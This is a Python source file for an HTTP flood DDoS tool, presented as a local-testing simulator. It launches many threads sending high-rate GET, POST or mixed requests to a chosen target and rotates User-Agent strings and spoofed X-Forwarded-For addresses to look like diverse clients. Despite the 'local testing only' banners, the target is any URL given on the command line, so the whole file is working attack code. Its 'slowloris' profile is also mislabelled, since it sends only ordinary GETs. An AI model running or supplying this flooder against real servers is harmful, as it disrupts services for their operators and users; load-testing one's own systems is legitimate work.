"""
HTTP Flood Attack Simulator — multi-threaded DDoS traffic generator.

Sends high-volume HTTP requests to the victim server to simulate
volumetric DDoS flooding (HTTP GET / POST flood).

Safety: Designed for LOCAL testing only.  Never target production systems.

Usage:
    python http_flood.py --target http://127.0.0.1:8888 \
                         --threads 50 --duration 60 --rate 500
"""

from __future__ import annotations

import argparse
import logging
import random
import string
import sys
import threading
import time
from collections import defaultdict
from dataclasses import dataclass, field
from typing import List

import requests

# ---------------------------------------------------------------------------
# Logging
# ---------------------------------------------------------------------------
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
)
logger = logging.getLogger("http_flood")

# ---------------------------------------------------------------------------
# Attack profiles
# ---------------------------------------------------------------------------
ATTACK_PROFILES = {
    "get_flood": {
        "method": "GET",
        "paths": ["/", "/api/data", "/api/compute", "/api/slow", "/api/search?q=flood"],
        "description": "High-rate GET requests across multiple endpoints",
    },
    "post_flood": {
        "method": "POST",
        "paths": ["/api/submit"],
        "description": "POST flood with random payloads",
    },
    "slowloris": {
        "method": "GET",
        "paths": ["/api/slow"],
        "description": "Slow connection exhaustion (partial headers)",
    },
    "mixed": {
        "method": "MIXED",
        "paths": ["/", "/api/data", "/api/compute", "/api/slow", "/api/submit"],
        "description": "Mixed GET/POST with varying payloads",
    },
}

# ---------------------------------------------------------------------------
# Statistics
# ---------------------------------------------------------------------------
@dataclass
class AttackStats:
    total_sent: int = 0
    total_success: int = 0
    total_failed: int = 0
    status_codes: dict = field(default_factory=lambda: defaultdict(int))
    lock: threading.Lock = field(default_factory=threading.Lock)

    def record(self, success: bool, status_code: int | None = None):
        with self.lock:
            self.total_sent += 1
            if success:
                self.total_success += 1
                if status_code:
                    self.status_codes[status_code] += 1
            else:
                self.total_failed += 1


# ---------------------------------------------------------------------------
# Worker
# ---------------------------------------------------------------------------
def _random_payload(size: int = 512) -> bytes:
    return "".join(random.choices(string.ascii_letters + string.digits, k=size)).encode()


def _random_headers() -> dict:
    """Generate randomised HTTP headers to mimic diverse clients."""
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
        "Mozilla/5.0 (X11; Linux x86_64)",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X)",
        "curl/7.88.1",
        "python-requests/2.31.0",
    ]
    return {
        "User-Agent": random.choice(user_agents),
        "Accept": "*/*",
        "X-Forwarded-For": f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}",
        "Connection": "keep-alive",
    }


def _worker(
    target: str,
    profile: dict,
    stats: AttackStats,
    stop_event: threading.Event,
    rate_limit: float,
    thread_id: int,
):
    """Single attacker thread."""
    session = requests.Session()
    method = profile["method"]
    paths = profile["paths"]
    interval = 1.0 / rate_limit if rate_limit > 0 else 0

    while not stop_event.is_set():
        path = random.choice(paths)
        url = f"{target.rstrip('/')}{path}"
        headers = _random_headers()

        try:
            if method == "GET":
                r = session.get(url, headers=headers, timeout=5)
            elif method == "POST":
                r = session.post(url, headers=headers, data=_random_payload(), timeout=5)
            elif method == "MIXED":
                if random.random() < 0.6:
                    r = session.get(url, headers=headers, timeout=5)
                else:
                    r = session.post(url, headers=headers, data=_random_payload(), timeout=5)
            else:
                r = session.get(url, headers=headers, timeout=5)

            stats.record(True, r.status_code)
        except requests.RequestException:
            stats.record(False)

        if interval > 0:
            time.sleep(interval)


# ---------------------------------------------------------------------------
# Reporter
# ---------------------------------------------------------------------------
def _reporter(stats: AttackStats, stop_event: threading.Event, interval: float = 2.0):
    """Periodic stats printer."""
    prev_sent = 0
    while not stop_event.is_set():
        time.sleep(interval)
        with stats.lock:
            delta = stats.total_sent - prev_sent
            rps = delta / interval
            prev_sent = stats.total_sent
            logger.info(
                "Sent: %d | Success: %d | Failed: %d | RPS: %.1f",
                stats.total_sent,
                stats.total_success,
                stats.total_failed,
                rps,
            )


# ---------------------------------------------------------------------------
# Main attack orchestrator
# ---------------------------------------------------------------------------
def run_attack(
    target: str,
    profile_name: str = "get_flood",
    num_threads: int = 10,
    duration: int = 30,
    rate_per_thread: float = 50.0,
):
    """Launch the attack with the given parameters."""
    profile = ATTACK_PROFILES.get(profile_name)
    if not profile:
        logger.error("Unknown profile '%s'. Available: %s", profile_name, list(ATTACK_PROFILES.keys()))
        return

    logger.info("=" * 60)
    logger.info("HTTP FLOOD ATTACK SIMULATOR")
    logger.info("Target:    %s", target)
    logger.info("Profile:   %s — %s", profile_name, profile["description"])
    logger.info("Threads:   %d", num_threads)
    logger.info("Duration:  %d s", duration)
    logger.info("Rate/thr:  %.1f req/s", rate_per_thread)
    logger.info("Est. total: ~%.0f req/s", rate_per_thread * num_threads)
    logger.info("=" * 60)

    stats = AttackStats()
    stop_event = threading.Event()
    threads: List[threading.Thread] = []

    # Reporter thread
    reporter = threading.Thread(target=_reporter, args=(stats, stop_event), daemon=True)
    reporter.start()

    # Worker threads
    for i in range(num_threads):
        t = threading.Thread(
            target=_worker,
            args=(target, profile, stats, stop_event, rate_per_thread, i),
            daemon=True,
        )
        threads.append(t)
        t.start()

    logger.info("All %d threads started. Running for %d seconds ...", num_threads, duration)

    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        logger.info("Interrupted by user.")

    stop_event.set()
    logger.info("Stopping threads ...")
    for t in threads:
        t.join(timeout=3)

    logger.info("=" * 60)
    logger.info("ATTACK COMPLETE")
    logger.info("Total requests sent:   %d", stats.total_sent)
    logger.info("Successful:            %d", stats.total_success)
    logger.info("Failed:                %d", stats.total_failed)
    logger.info("Status code breakdown: %s", dict(stats.status_codes))
    logger.info("=" * 60)


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def main():
    parser = argparse.ArgumentParser(
        description="HTTP Flood DDoS Simulator — LOCAL TESTING ONLY",
    )
    parser.add_argument(
        "--target",
        default="http://127.0.0.1:8888",
        help="Victim server URL (default: http://127.0.0.1:8888)",
    )
    parser.add_argument(
        "--profile",
        choices=list(ATTACK_PROFILES.keys()),
        default="get_flood",
        help="Attack profile (default: get_flood)",
    )
    parser.add_argument(
        "--threads",
        type=int,
        default=10,
        help="Number of attacker threads (default: 10)",
    )
    parser.add_argument(
        "--duration",
        type=int,
        default=30,
        help="Attack duration in seconds (default: 30)",
    )
    parser.add_argument(
        "--rate",
        type=float,
        default=50.0,
        help="Requests per second per thread (default: 50)",
    )
    args = parser.parse_args()

    # Safety banner
    print("\n" + "!" * 60)
    print("  WARNING: This tool is for LOCAL TESTING ONLY.")
    print("  Never target systems you do not own.")
    print("!" * 60 + "\n")

    run_attack(
        target=args.target,
        profile_name=args.profile,
        num_threads=args.threads,
        duration=args.duration,
        rate_per_thread=args.rate,
    )


if __name__ == "__main__":
    main()
